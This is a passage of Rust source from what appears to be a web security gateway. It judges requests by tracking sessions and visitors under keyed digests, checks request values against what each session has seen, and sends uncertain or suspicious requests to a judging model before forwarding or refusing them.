                let origins = self
                    .origin_counts
                    .lock()
                    .unwrap_or_else(PoisonError::into_inner);
                let most = origins.values().copied().max().unwrap_or(0);
                if most == 0 {
                    return;
                }
                let tied: HashSet<Digest16> = if most <= 1 {
                    HashSet::new()
                } else {
                    origins
                        .iter()
                        .filter(|(_, count)| **count == most)
                        .map(|(origin, _)| *origin)
                        .collect()
                };
                (most, tied)
            };
            let mut best: Option<(u64, Digest16, usize)> = None;
            for (index, site) in sites.iter().enumerate() {
                let Some(guard) = site.try_lock() else {
                    continue;
                };
                if let Some((last_ms, id)) = guard.store.oldest_session_for(most, &tied)
                    && best.is_none_or(|(best_ms, best_id, _)| (last_ms, id) < (best_ms, best_id))
                {
                    best = Some((last_ms, id, index));
                }
            }
            // If every site holding sessions of the globally largest origin(s) is locked, defer
            // eviction rather than blocking or evicting a smaller origin's session.
            let Some((_, victim_id, victim_site)) = best else {
                return;
            };
            let Some(mut guard) = sites[victim_site].try_lock() else {
                return;
            };
            let before = guard.store.len();
            guard.store.remove_session(&victim_id);
            self.sync_store(before, &mut guard.store);
        }
    }

    /// The key of the context a credential's session keeps on `site`. Each site learns its own
    /// context, so the same credential on another site starts from nothing (docs/01 section 1.2).
    fn session_key(&self, site: &str, credential: &str) -> Digest16 {
        self.key
            .mac("site-session", format!("{site}\0{credential}").as_bytes())
    }

    /// The key of the context a client address keeps on `site`, for the requests that carry no
    /// credential (docs/01 section 1.2).
    fn address_key(&self, site: &str, client: &str) -> Digest16 {
        self.key
            .mac("site-address", format!("{site}\0{client}").as_bytes())
    }

    /// The key a Jev call is counted against: the credential's while its session is live, and the
    /// client address group's otherwise. These budgets are shared by all sites (docs/02 section
    /// 2.5).
    fn budget_key(&self, request: &RequestFacts<'_>, session_live: bool) -> Digest16 {
        match request
            .credential
            .filter(|credential| session_live && !credential.is_empty())
        {
            Some(credential) => self.key.mac("session", credential.as_bytes()),
            None => self
                .key
                .mac("address", address_group(request.client).as_bytes()),
        }
    }

    /// The key of the address group of `client`: what a session records as the source that
    /// created it, and what the calls of all the sessions of that source are counted under
    /// (docs/02 section 2.5). A keyed hash, so no address is kept.
    fn origin_key(&self, client: &str) -> Digest16 {
        self.key
            .mac("address-group", address_group(client).as_bytes())
    }

    fn visitor_key(&self, site: &str, version: i64, cookie: &str) -> Digest16 {
        self.key.mac(
            "site-visitor",
            format!("{site}\0{version}\0{cookie}").as_bytes(),
        )
    }

    /// Mint a gateway-only cookie for a successful anonymous entry. Only a
    /// keyed digest is retained. The edge supplies a fresh UUID per request.
    #[must_use]
    pub fn issue_visitor(&self, site: &str, version: i64, request_id: &str) -> (Visitor, String) {
        let mac = self.key.mac("visitor-cookie", request_id.as_bytes());
        let cookie = format!("xsv1_{:032x}", u128::from_be_bytes(mac));
        let id = self.visitor_key(site, version, &cookie);
        (Visitor::new(id, None, true), cookie)
    }

    /// Resolve a cookie only against live state. Never create a context under
    /// a client-supplied id. Validation runs behind the response learner fence.
    #[must_use]
    pub fn visitor(
        &self,
        site: &str,
        version: i64,
        cookie: &str,
        request: &RequestFacts<'_>,
    ) -> Option<Visitor> {
        let id = self.visitor_key(site, version, cookie);
        let path = self.key.mac("visitor-asset", request.path.as_bytes());
        let site = self.site(site);
        let mut guard = site.lock();
        let context = guard.store.existing(id, request.now_ms)?;
        if context.age_seconds(request.now_ms) >= VISITOR_SECONDS {
            return None;
        }
        let source = context.assets.get(&path).copied().filter(|_| {
            request.credential.is_none()
                && matches!(request.method, "GET" | "HEAD")
                && request.query.is_none()
                && request.body.is_empty()
                && !request.body_over_limit
                && request.method_overrides.is_empty()
                && request.route.is_none_or(|route| route.api().is_none())
        });
        let mut visitor = Visitor::new(id, source, false);
        visitor.shadow = context.flows.shadow;
        if request.credential.is_none() && request.query.is_some() && request.method == "GET" {
            visitor.style_source = context.styles.as_ref().map(|page| page.source());
        }
        Some(visitor)
    }

    /// Recheck the selected page after connecting to the origin, including on retries.
    /// Returns whether the request may still be forwarded under the site's current mode.
    #[must_use]
    pub fn recheck_forwarding(
        &self,
        site: &SiteSpec,
        visitor: Option<Visitor>,
        record: &mut DecisionRecord,
        now: u64,
    ) -> bool {
        // A forwarded Unjudged visitor action still has live page and flow
        // prerequisites. Only an observation already marked WouldBlock skips them.
        if record.outcome == Outcome::WouldBlock {
            return true;
        }
        if styles::checked(&record.trace) {
            if styles::recheck(
                &mut self.site(site.name()).lock(),
                visitor,
                &record.trace,
                now,
            ) {
                return true;
            }
            if let Some(audit) = record.trace.business_ai.as_mut() {
                audit.policy = "stale_evidence".into();
                audit.reason_source = "gateway".into();
            }
        } else {
            let Some(action) = record
                .trace
                .action
                .as_mut()
                .filter(|a| a.mode == ActionMode::Active)
            else {
                return true;
            };
            let check = self.site(site.name()).lock().check_visitor_source(
                visitor,
                action,
                now,
                &record.request_id,
                true,
            );
            let Err(reason) = check else { return true };
            reason.clone_into(&mut action.reason);
        }
        let (path, outcome, forward, _) =
            apply_policy(site, Verdict::Unsafe(DecisionPath::NoSession));
        record.decision_path = path;
        record.outcome = outcome;
        if !forward {
            record.trace.refused = Some("unauthenticated".to_owned());
            record.trace.response = Some(not_forwarded());
        }
        forward
    }

    /// Drop anonymous evidence at a login boundary.
    pub fn forget_visitor(&self, site: &str, visitor: Visitor) {
        self.with_site(&self.site(site), |state| {
            state.store.remove_session(&visitor.id);
        });
    }

    /// Decides one request (docs/01 section 1.4 steps 1 to 7) and returns the
    /// row that describes the decision.
    pub async fn judge(&self, site: &SiteSpec, request: &RequestFacts<'_>) -> Judgement {
        self.judge_with_visitor(site, request, None).await
    }

    /// Judge an edge request with its already resolved anonymous context.
    pub async fn judge_with_visitor(
        &self,
        site: &SiteSpec,
        request: &RequestFacts<'_>,
        visitor: Option<Visitor>,
    ) -> Judgement {
        self.judge_with_page(site, request, visitor, None, "missing")
            .await
    }

    /// Evaluate a request using only a page report validated by the edge.
    pub async fn judge_with_page(
        &self,
        site: &SiteSpec,
        request: &RequestFacts<'_>,
        visitor: Option<Visitor>,
        page: Option<&PageReport>,
        hook: &str,
    ) -> Judgement {
        self.judge_with_inspection(site, request, visitor, page, hook, None)
            .await
    }

    /// Evaluate the current request with an optional, additional edge-local
    /// inspection. Only the gateway can supply this value. It never comes
    /// from a header, page report, model answer, or prior decision.
    // The steps for one request stay in one function, in the order they happen, as observe() does.
    #[allow(clippy::too_many_lines)]
    pub async fn judge_with_inspection(
        &self,
        site: &SiteSpec,
        request: &RequestFacts<'_>,
        visitor: Option<Visitor>,
        page: Option<&PageReport>,
        hook: &str,
        inspection: Option<SafetyVerdict>,
    ) -> Judgement {
        let started = Instant::now();
        let routed = resolved_of(request);
        let resolved: &Resolved = &routed;
        let mut record = base_row(Some(site), request, resolved);
        let correlation = visitor.filter(|_| request.credential.is_none());
        let visitor = correlation.filter(|v| v.live());
        record.trace.visitor = visitor.map(Visitor::label);
        // Entries and bypass patterns see the logical path (URL path plus the
        // interface name). An unknown interface has no such path: it is never an
        // entry and never bypassed.
        let logical = resolved.entry_path();
        if let Some(pattern) =
            logical.and_then(|path| site.matching_method_bypass(request.method, path))
            && (!site.strict_entries()
                || (resolved.api().is_none()
                    && resolved.logical_path() == request.path
                    && request.method_overrides.is_empty()
                    && request.body.is_empty()
                    && request.query.is_none()))
        {
            record.trace.asset_source = visitor.and_then(|v| v.source).and_then(request_text);
            record.decision_path = DecisionPath::Bypass;
            record.outcome = Outcome::Allowed;
            record.trace.bypass = Some(pattern.to_owned());
            record.trace.timing.judge_ms = elapsed_millis(started);
            record.trace.business_ai = site.business_ai().map(|_| TraceBusinessAi {
                mode: "static".into(),
                policy: "static".into(),
                ..TraceBusinessAi::default()
            });
            return Judgement {
                analysis: None,
                bound: None,
                forward: true,
                file: None,
                refuse_status: 0,
                record,
                sent: Vec::new(),
                typed: Vec::new(),
                echo: Vec::new(),
                skip_learning: false,
                password: false,
            };
        }
        let entry = logical.and_then(|path| site.matching_method_entry(request.method, path));
        let address = visitor.map_or_else(
            || self.address_key(site.policy_scope(), request.client),
            |v| v.id,
        );
        let origin = self.origin_key(request.client);
        let credential = request
            .credential
            .filter(|credential| !credential.is_empty());
        let scope = site.policy_scope();
        let credential_id = credential.map(|credential| self.session_key(scope, credential));
        let credential_token_digest = credential.map(|credential| {
            self.key
                .mac("value", credential_token(site, credential).as_bytes())
        });
        let mut extracted = extract_request_prefix(
            request.path,
            request.query,
            request.content_type,
            request.body,
            request.body_over_limit,
        );
        settle_values(&mut extracted, resolved);
        let password = carries_password(&extracted);
        let tuning = Tuning::new(site, self.jev.default_timeout());
        let path = resolved.logical_path();
        let unplaceable = tuning.objects.judges_public_access() && !is_templatable(path);
        let site_entry = self.site(site.name());
        // A credential that no session holds starts its session from the JSON login response that
        // issued it, when one is held, on any path (docs/01 section 1.7). This runs before anything
        // reads the session, so a session that does start is created already knowing what the login
        // returned. The credential is recognized only by a live session: one the origin answered
        // earlier, or the one the login just started (docs/01 section 1.2). Any other credential is
        // judged as no credential, so a made-up one cannot push real sessions out of the store or draw
        // a Jev budget of its own.
        let mut session_id = None;
        let mut unbound = None;
        let mut continued = None;
        let mut admin = false;
        let mut org = None;
        if let (Some(id), Some(token)) = (credential_id, credential_token_digest) {
            let mut guard = site_entry.lock();
            // A credential the origin reissued to a live session is another key of that session: it
            // names the session's context, not one of its own (docs/01 section 1.2).
            let resolved = guard.store.resolve(id, request.now_ms);
            if let Some(found) = resolved {
                session_id = Some(found.id);
                continued = found.first_use.then_some(Continued::Issued);
            }
            if resolved.is_none()
                && guard
                    .store
                    .has_claimable_login(scope, &token, request.now_ms)
            {
                guard = self.ensure_room_for(&site_entry, guard, 1, request.now_ms);
            }
            let before = guard.store.len();
            if resolved.is_none() {
                unbound = guard
                    .store
                    .start_from_login(scope, id, origin, token, request.now_ms);
                session_id = guard.store.contains(&id, request.now_ms).then_some(id);
            }
            if let Some(session) =
                session_id.and_then(|id| guard.store.existing(id, request.now_ms))
            {
                admin = session.identity().is_admin();
                org = session.identity().org_digest();
            }
            self.sync_store(before, &mut guard.store);
        }
        let entry = entry.filter(|_| {
            session_id.is_some()
                || !site.visitor_actions().is_some_and(|config| {
                    config.mode == ActionMode::Active
                        && config
                            .successor(request.method, request.path)
                            .is_some_and(|(_, next)| next.mode == ActionMode::Active)
                })
        });
        let unrecognized = credential_id.is_some() && session_id.is_none();
        // Protected operations never reuse header or cookie allows from ordinary requests.
        let context = session_id
            .or_else(|| entry.map(|_| address))
            .filter(|_| authorization::matching_rule(site, request.method, resolved).is_none());
        self.add_header_values(&site_entry, context, site, request, &tuning, &mut extracted);
        // A header or a cookie value is no object position: the map places nothing at it.
        let prepared_values: Vec<PreparedValue<'_>> = extracted
            .values
            .iter()
            .map(|value| {
                let digest = self.key.mac("value", value.value.as_bytes());
                let placed = request_place(tuning.objects, request.method, path, &value.at);
                let unplaced =
                    !value.inert && unplaceable && placed.key.is_none() && !is_header_at(&value.at);
                let slot = placed.slot(request.method, path, &value.at);
                let request_object = tuning.objects.class_of(&slot);
                PreparedValue {
                    digest,
                    slot,
                    request_object,
                    access: placed.access,
                    unplaced,
                }
            })
            .collect();
        let file = files::named(&self.key, site, request, &mut site_entry.lock(), session_id);
        let mut capture = None;
        let mut style = false;
        let mut writes = business::Writes::default();
        let business = site.business_ai().map(|_| {
            let stance = if request.body.trim_ascii_start().starts_with(b"{") {
                let guard = site_entry.lock();
                guard
                    .business
                    .envelopes
                    .stance(&self.key, request.path, &guard.business.kinds)
            } else {
                business::Stance::default()
            };
            let (mut candidate, frame) = business::RequestEvidence::extract_for(
                &self.key,
                site,
                request,
                &extracted,
                page,
                business::local::generation(&self.jev),
                stance,
            );
            capture = frame;
            let may_read_file = inspection == Some(SafetyVerdict::Benign)
                && entry.is_none()
                && page.is_none()
                && hook == "missing"
                && self.jev.model() == assessment::MODEL
                && prepared_values
                    .iter()
                    .all(|p| p.request_object.is_none() && p.access.is_none());
            let reference = if may_read_file && session_id.is_none() {
                styles::Reference::read(&self.key, request, visitor)
            } else {
                None
            };
            let mut guard = site_entry.lock();
            let SiteState {
                store, business, ..
            } = &mut *guard;
            if let Some(asked) = candidate.asked.take() {
                let id = crate::context::request_number(request.request_id);
                business.envelopes.expect(id, asked);
            }
            let session = session_id.and_then(|id| store.existing(id, request.now_ms));
            let mut form = business::FormAudit::default();
            let mut input =
                candidate.apply_for(session, Some(&*business), capture.as_mut(), &mut form);
            if let (Some(reference), Some(v)) = (reference, visitor) {
                style = reference.issued(&mut guard, v, request.now_ms) && styles::is_read(&input);
            }
            drop(guard);
            writes = std::mem::take(&mut form.writes);
            if style {
                // Only a verified dependency can disambiguate a verb in a filename.
                input.action = "list".into();
            }
            if page.is_none() {
                hook.clone_into(&mut input.hook);
            }
            input.incomplete |= extracted.truncated || request.body_over_limit;
            input.reading.unread |=
                extracted.truncated || extracted.method_field_unread || request.body_over_limit;
            let mut audit = TraceBusinessAi::from_input(&input, "sync");
            if input.hook == "missing" {
                audit.form_choice = form.choice;
                audit.form_pair = form.pair;
            }
            record.trace.business_ai = Some(audit);
            input
        });
        let local = capture
            .zip(business.as_ref())
            .and_then(|(c, b)| c.freeze(b));
        let cache_key = if business.is_some() {
            [0; 16]
        } else {
            self.cache_key(
                request,
                resolved,
                &extracted.values,
                site.policy_digest(),
                admin,
                org,
            )
        };
        let function = function_view(
            tuning.objects,
            request,
            &extracted,
            resolved.logical_path(),
            redaction_secret(Some(site), request),
            admin,
        );
        record.session = session_id.map(|id| label(&id)).unwrap_or_default();
        record.context = match (session_id, entry) {
            (Some(_), _) => Some(ContextKind::Session),
            (None, Some(_)) => Some(ContextKind::Address),
            (None, None) => None,
        };
        record.trace.entry = entry.map(str::to_owned);
        record.trace.values_truncated = extracted.truncated;
        record.trace.body_over_limit = request.body_over_limit;
        record.trace.body_bytes = request.body.len() as u64;
        record.trace.unrecognized_credential = unrecognized;
        let turn = Turn {
            inspection,
            site: &site_entry,
            spec: site,
            started,
            request,
            resolved,
            entry: entry.is_some(),
            visitor,
            file,
            style,
            session_id,
            address,
            origin,
            unbound,
            continued,
            extracted: &extracted,
            prepared_values: &prepared_values,
            business: business.as_ref(),
            local: local.as_ref(),
            unplaceable,
            cache_key: &cache_key,
            tuning: &tuning,
            secret: redaction_secret(Some(site), request),
            function,
        };
        let mut jev = None;
        let mut analysis = None;
        let mut sent = Vec::new();
        let mut typed = Vec::new();
        let mut echo = Vec::new();
        let plan = if business.is_some() && inspection == Some(SafetyVerdict::Attack) {
            Plan::Done(Verdict::Unsafe(DecisionPath::AuthorizationDenied))
        } else {
            self.plan(&turn, &mut record, &mut sent, &mut typed, &mut echo)
        };
        let verdict = match plan {
            Plan::Done(verdict) => {
                if let Some(input) = turn.business
                    && matches!(verdict, Verdict::Unsafe(_))
                {
                    analysis = self
                        .defer_analysis(&turn, input, &mut record, verdict)
                        .map(Box::new);
                }
                verdict
            }
            Plan::Ask {
                session_id: active_session,
                limit_keys,
                values,
            } => {
                let (verdict, row) = self
                    .ask_jev(
                        &turn,
                        active_session,
                        &limit_keys,
                        values,
                        &mut record.trace,
                    )
                    .await;
                if !matches!(
                    verdict,
                    Verdict::Unsafe(DecisionPath::NoSession | DecisionPath::VisitorRejected)
                ) {
                    jev = Some(row);
                }
                if let Some(action) = record.trace.action.as_mut()
                    && matches!(verdict, Verdict::Safe(_) | Verdict::Unjudged(_))
                    && let Err(reason) = turn.check_source(&mut turn.site.lock(), action)
                {
                    reason.clone_into(&mut action.reason);
                    Verdict::Unsafe(DecisionPath::NoSession)
                } else {
                    verdict
                }
            }
        };
        let partial = jev.as_ref().is_some_and(|row| row.left_out.is_some());
        let verdict = authorization::resolve(&mut record.trace, verdict, partial);
        if let Some(audit) = record.trace.business_ai.as_mut()
            && audit.form_pair.is_some()
            && !self.recheck_form_pair(
                site,
                session_id,
                request.credential,
                request.request_id,
                turn.current_ms(),
            )
        {
            audit.form_pair = None;
        }
        let verdict = self.review_business(&turn, &mut record.trace, verdict, jev.as_ref());
        let verdict = styles::require_complete(&turn, &mut record.trace, verdict, jev.as_ref());
        let (decision_path, outcome, forward, refuse_status) = business_ai::policy(
            site,
            verdict,
            &mut record.trace,
            matches!(verdict, Verdict::Unjudged(_))
                && (turn.inspection.is_some()
                    || turn.requires_checked_edit()
                    || turn.local.is_some()
                    || (site.business_ai().is_some() && self.local_context())
                    || jev
                        .as_ref()
                        .is_some_and(|row| row.model == assessment::MODEL)
                    || self.jev.model() == assessment::MODEL),
        );
        if !forward || outcome == Outcome::WouldBlock {
            authorization::cancel(&turn);
            self.cancel_business(site, session_id, request.request_id, turn.current_ms());
        } else if site.business_ai().is_some() {
            let mut guard = site_entry.lock();
            let SiteState {
                store, business, ..
            } = &mut *guard;
            let session = session_id.and_then(|id| store.existing(id, turn.current_ms()));
            business::store_written(business, session, writes);
        }
        let mut skip_learning = record.trace.action.is_some()
            || styles::checked(&record.trace)
            || (site.strict_entries() && outcome != Outcome::Allowed);
        if forward && extracted.truncated {
            // Values the extraction did not reach are echoed like any other, so
            // every token of the request is noted instead. When they do not fit,
            // this response teaches nothing (docs/01 section 1.2).
            if let Some(digests) = self.token_digests(request) {
                sent.extend(digests);
            } else {
                sent.clear();
                typed.clear();
                skip_learning = true;
            }
        }
        if forward && authorization::protected_source(&turn) {
            // A typed value may legitimately appear in an ordinary JSON id field.
            // Strict sources must never turn a client echo into a permission.
            echo.extend(turn.prepared_values.iter().map(|v| v.digest));
        }
        record.trace.partly_judged = partial;
        record.decision_path = decision_path;
        record.outcome = outcome;
        record.jev = jev;
        if matches!(outcome, Outcome::Blocked | Outcome::WouldBlock)
            && let Some(visitor) = visitor
            && let Some(flow) = record.trace.action.as_mut().and_then(|a| a.flow.as_mut())
            && matches!(flow.reason.as_str(), "matched" | "pending")
        {
            if let Some(session) = turn
                .site
                .lock()
                .store
                .existing(visitor.id, turn.current_ms())
            {
                session.flows.close(request.request_id);
            }
            if flow.stage == "create" {
                flow.reason = "closed".into();
            }
        }
        if let Some(handle) = correlation
            && site
                .visitor_actions()
                .and_then(|config| config.successor(request.method, request.path))
                .is_some_and(|(_, next)| next.mode == ActionMode::Preview)
        {
            self.flow_trace(site, request, handle, &mut record, turn.current_ms());
        }
        if outcome == Outcome::Blocked {
            record.trace.refused = Some(
                match refuse_status {
                    401 => "unauthenticated",
                    429 => "rate_limited",
                    _ => "forbidden",
                }
                .to_owned(),
            );
        }
        if !forward {
            record.trace.response = Some(not_forwarded());
        }
        record.trace.timing.judge_ms = elapsed_millis(started);
        Judgement {
            analysis,
            bound: session_id
                .filter(|_| forward && (site.authorization().is_some() || business.is_some())),
            forward,
            file: turn.file.map(|file| file.read).filter(|_| forward),
            refuse_status,
            record,
            sent: if forward { sent } else { Vec::new() },
            typed: if forward { typed } else { Vec::new() },
            echo: if forward { echo } else { Vec::new() },
            skip_learning: forward && skip_learning,
            password,
        }
    }

    /// Steps 2 to 5: everything that can be settled without calling Jev. Fills
    /// the trace's values and session as it goes, and collects into `sent`,
    /// `typed`, and `echo` the digests whose echoes this request's own response
    /// must filter before learning.
    fn plan(
        &self,
        turn: &Turn<'_>,
        record: &mut DecisionRecord,
        sent: &mut Vec<Digest16>,
        typed: &mut Vec<Digest16>,
        echo: &mut Vec<Digest16>,
    ) -> Plan {
        let request = turn.request;
        if let Some(verdict) = authorization::preflight(turn, &mut record.trace) {
            return Plan::Done(verdict);
        }
        if turn.public_asset() {
            let source = turn.visitor.and_then(|v| v.source);
            record.trace.asset_source = source
                .or(turn.file.map(|file| file.source))
                .and_then(request_text);
            let path = if let Some(audit) = record.trace.business_ai.as_mut() {
                audit.mode = "static".into();
                audit.policy = "static".into();
                DecisionPath::Bypass
            } else {
                DecisionPath::FastAllow
            };
            return Plan::Done(Verdict::Safe(path));
        }
        if turn.business.is_some_and(business::confirmed_denial) {
            return Plan::Done(Verdict::Unsafe(DecisionPath::AuthorizationDenied));
        }
        if turn.visitor_operation() {
            if let Some(plan) = self.plan_stylesheet(turn, &mut record.trace, sent, typed, echo) {
                return plan;
            }
            return self.plan_visitor(turn, &mut record.trace, sent, typed, echo);
        }
        let session_limit_key = turn.session_id.map(|_| self.budget_key(request, true));
        let address_limit_key = self.budget_key(request, false);
        let mut guard = turn.site.lock();
        if turn.session_id.is_none() && !guard.store.contains(&turn.address, request.now_ms) {
            if turn.visitor.is_some() {
                return Plan::Done(Verdict::Unsafe(DecisionPath::NoSession));
            }
            guard = self.ensure_room_for(turn.site, guard, 1, request.now_ms);
        }
        let mut before = guard.store.len();
        // Look up an existing session without recreating it if global eviction dropped it since the
        // start of `judge`. An evicted non-entry request is refused rather than restoring an empty
        // session; an evicted entry request falls back to its address context.
        let mut effective_session = turn.session_id;
        let (session, limit_keys): (&mut SessionContext, Vec<Digest16>) = match turn.session_id {
            Some(id) => {
                if let Some(existing) = guard.store.existing(id, request.now_ms) {
                    (
                        existing,
                        vec![session_limit_key.unwrap_or(address_limit_key)],
                    )
                } else {
                    effective_session = None;
                    record.session.clear();
                    record.trace.unrecognized_credential = true;
                    if !turn.entry {
                        record.context = None;
                        self.sync_store(before, &mut guard.store);
                        drop(guard);
                        return Plan::Done(Verdict::Unsafe(DecisionPath::NoSession));
                    }
                    record.context = Some(ContextKind::Address);
                    if !guard.store.contains(&turn.address, request.now_ms) {
                        guard = self.ensure_room_for(turn.site, guard, 1, request.now_ms);
                        before = guard.store.len();
                    }
                    (
                        guard
                            .store
                            .session(turn.address, turn.origin, request.now_ms),
                        vec![address_limit_key],
                    )
                }
            }
            None => (
                guard
                    .store
                    .session(turn.address, turn.origin, request.now_ms),
                vec![address_limit_key],
            ),
        };
        let planned = authorization::reserve(
            &self.key,
            turn,
            effective_session,
            session,
            &mut record.trace,
        )
        .and_then(|()| Self::finish_plan(turn, session, &mut record.trace, sent, typed, echo));
        self.sync_store(before, &mut guard.store);
        match planned {
            Ok(values) => Plan::Ask {
                session_id: effective_session,
                limit_keys,
                values,
            },
            Err(verdict) => Plan::Done(verdict),
        }
    }

    fn plan_visitor(
        &self,
        turn: &Turn<'_>,
        trace: &mut Trace,
        sent: &mut Vec<Digest16>,
        typed: &mut Vec<Digest16>,
        echo: &mut Vec<Digest16>,
    ) -> Plan {
        let refused = Plan::Done(Verdict::Unsafe(DecisionPath::NoSession));
        let Some(config) = turn.spec.visitor_actions() else {
            return refused;
        };
        let request = turn.request;
        let successor = config
            .successor(request.method, request.path)
            .filter(|(_, next)| {
                next.mode == ActionMode::Active && config.mode == ActionMode::Active
            });
        let Some(rule) = successor.map(|(root, _)| root).or_else(|| {
            config
                .rules
                .iter()
                .find(|r| r.key.split_once(' ') == Some((request.method, request.path)))
        }) else {
            return refused;
        };
        let action = trace.action.insert(flow::action(
            rule,
            config.mode,
            successor.map(|(_, next)| next),
            request.credential.is_some(),
        ));
        let Some(visitor) = turn.visitor else {
            return refused;
        };
        let Some(authority) = visitor.authority else {
            return refused;
        };
        let conflict = turn.spec.action_conflict(rule)
            || turn.function.as_ref().is_some_and(|f| f.attempt)
            || turn
                .prepared_values
                .iter()
                .any(|v| v.request_object.is_some() || v.access.is_some());
        let valid = visitor.eligible
            && successor.map_or_else(
                || crate::actions::accepts(rule, request),
                |(_, next)| crate::actions::fields_match(request, &next.fields),
            );
        let address_limit = self.budget_key(request, false);
        let mut guard = turn.site.lock();
        let now = turn.current_ms();
        let Some(session) = guard
            .store
            .existing(visitor.id, now)
            .filter(|s| s.age_seconds(now) < VISITOR_SECONDS)
        else {
            return refused;
        };
        let entry = self.key.mac("action-entry", rule.from.entry.as_bytes());
        let evidence = session.pages.inspect(authority, entry, now, action);
        let reason = match evidence {
            "action_matched" if conflict => "policy_conflict",
            "action_matched" if !valid => "shape_mismatch",
            "action_matched" if turn.extracted.truncated => "incomplete",
            other => other,
        };
        reason.clone_into(&mut action.reason);
        if config.mode == ActionMode::Preview || evidence != "action_matched" {
            return refused;
        }
        if reason != "action_matched" {
            trace.function = turn.function.as_ref().and_then(FunctionView::trace);
            return Plan::Done(Verdict::Unsafe(DecisionPath::VisitorRejected));
        }
        if let Some(next) = &rule.continuation
            && !flow::prepare(session, &self.key, next, request, authority, action, now)
        {
            action.reason = "flow_missing".into();
            return Plan::Done(Verdict::Unsafe(DecisionPath::VisitorRejected));
        }
        match Self::finish_plan(turn, session, trace, sent, typed, echo) {
            Ok(mut values) => {
                if let Some((_, next)) = successor
                    && !flow::bind(rule, next, &mut values, trace)
                {
                    if let Some(action) = trace.action.as_mut() {
                        action.reason = "incomplete".into();
                    }
                    return Plan::Done(Verdict::Unsafe(DecisionPath::VisitorRejected));
                }
                Plan::Ask {
                    session_id: None,
                    limit_keys: vec![address_limit],
                    values,
                }
            }
            Err(verdict) => Plan::Done(verdict),
        }
    }

    fn finish_plan(
        turn: &Turn<'_>,
        session: &SessionContext,
        trace: &mut Trace,
        sent: &mut Vec<Digest16>,
        typed: &mut Vec<Digest16>,
        echo: &mut Vec<Digest16>,
    ) -> Result<Vec<StateValue>, Verdict> {
        let request = turn.request;
        let tuning = turn.tuning;
        let mut planned = Self::plan_values(turn, session, sent, typed, echo);
        if turn.business.is_some() {
            business_ai::minimize(&mut planned, turn);
        }
        let PlannedValues {
            values,
            shown,
            all_known,
            attempted,
            unplaceable,
        } = planned;
        trace.values = shown;
        trace.session = Some(TraceSession {
            age_seconds: session.age_seconds(request.now_ms),
            known_values: session.seen_len(),
            entries_passed: None,
            recent: None,
            identity: session.identity().tag(),
            login_request_id: session.login_request().and_then(request_text),
            context_start_ref: turn
                .session_id
                .and(session.context_start)
                .and_then(request_text),
            // A credential no session holds was judged in its address; the reason its login did not bind
            // is still the one the entry records (docs/01 section 1.7).
            login_unbound: session.login_unbound().or(turn.unbound),
            continued: turn.continued,
        });
        let function = turn.function.as_ref();
        trace.function = function.and_then(FunctionView::trace);
        // A function the table makes an attempt, or does not know, is never fast-allowed: it goes to Jev,
        // even when every value of it was verified (docs/01 section 1.4).
        let attempt = function.is_some_and(|view| view.attempt);
        let unknown_function = function.is_some_and(|view| view.unknown);
        // An unknown interface always goes to Jev: neither its values nor a cached
        // allow of another request can settle it. A path the map cannot place does too.
        let unknown = turn.resolved.is_unknown();
        if turn.business.is_some() || turn.visitor_operation() {
            return Ok(values);
        }
        if all_known
            && !attempted
            && !unplaceable
            && !turn.extracted.truncated
            && !unknown
            && !attempt
            && !unknown_function
        {
            return Err(Verdict::Safe(DecisionPath::FastAllow));
        }
        // An attempt goes to Jev, whatever an earlier allow of the same request said.
        // A request with unread values is never settled by an earlier allow either:
        // the key covers only the values that were read.
        if tuning.cache_ms > 0
            && trace.authorization.is_none()
            && !unknown
            && !attempted
            && !unplaceable
            && !attempt
            && !turn.extracted.truncated
            && let Some(source) = session.cached_allow(turn.cache_key, request.now_ms)
        {
            trace.cache_source = request_text(source);
            return Err(Verdict::Safe(DecisionPath::CachedAllow));
        }
        Ok(values)
    }

    /// Settles each value of the request against what the session saw: fills the
    /// state's values and the trace's values, and collects into `sent`, `typed`,
    /// and `echo` the digests whose echoes this request's own response must
    /// filter before learning.
    fn plan_values(
        turn: &Turn<'_>,
        session: &SessionContext,
        sent: &mut Vec<Digest16>,
        typed: &mut Vec<Digest16>,
        echo: &mut Vec<Digest16>,
    ) -> PlannedValues {
        let tuning = turn.tuning;
        let path = turn.resolved.logical_path();
        let unplaceable = turn.unplaceable;
        let mut all_known = true;
        let mut attempted = false;
        let mut values = Vec::new();
        let mut shown = Vec::with_capacity(turn.extracted.values.len());
        let admin = session.identity().is_admin();
        let policy = authorization::rule(turn);
        for (value, prepared) in turn.extracted.values.iter().zip(turn.prepared_values) {
            let used = Used {
                value: &value.value,
                path,
                key: value.key.as_deref(),
                segment: path_segment(&value.at),
            };
            // A header or cookie value is never matched against what the origin showed: it names
            // no object, and an origin that reflects it proves nothing.
            let header = is_header_at(&value.at);
            let seen = session.lookup_digest(&prepared.digest).filter(|_| !header);
            // The state and the trace both take their sources from this one
            // ranking, so `seen_as[j]` and `sources[j]` always name the same origin.
            let ranked = seen
                .map(|seen| seen.ranked(used, &tuning.rules))
                .unwrap_or_default();
            let unplaced = prepared.unplaced;
            let slot = prepared.slot.clone();
            let request_object = prepared.request_object;
            let access = prepared.access;
            // The origins that show the value as the kind of object the request names for
            // it; the site's tiers then say which of them prove a right (docs/01 section 1.4).
            let shown_as_object = seen
                .map(|seen| {
                    seen.shown_origins(used, &tuning.rules, request_object, |origin| {
                        origin_object(tuning.objects, origin)
                    })
                })
                .unwrap_or_default();
            let judged = tiers::judge(
                &ranked,
                &shown_as_object,
                access,
                tuning.objects,
                admin,
                session.identity().org_digest(),
                turn.request.method,
            );
            // A value no position governs is neither verified nor an attempt: the map cannot say
            // where it sits, so Jev decides it, and the trace labels it unplaced.
            let verified = prepared.verified(policy, value, judged);
            // An attempt goes to Jev marked as one; the gateway never allows it on its own.
            let attempt = judged.attempt.filter(|_| !value.inert && !unplaced);
            if !verified {
                let turned_down =
                    attempt.is_some() || (!value.inert && !shown_as_object.is_empty());
                Self::note_echo(
                    value,
                    prepared.digest,
                    turn.extracted.truncated,
                    turned_down,
                    sent,
                    typed,
                    echo,
                );
            }
            let origins = ranked_origins(tuning.objects, &ranked);
            if !value.inert {
                all_known &= verified;
                attempted |= attempt.is_some();
                values.push(StateValue {
                    verified,
                    at: value.at.clone(),
                    value: value.value.clone(),
                    part: None,
                    key: value.key.clone(),
                    seen_as: seen_as_texts(&ranked, &origins.objects, &origins.tiers),
                    object: request_object.map(str::to_owned),
                    public_access: access,
                    attempt,
                    whole_kind: None,
                });
            }
            let place = Place {
                slot,
                object: request_object.map(str::to_owned),
                origin_objects: origins.objects,
                origin_tiers: origins.tiers,
                public_access: access,
                attempt,
                unplaced,
            };
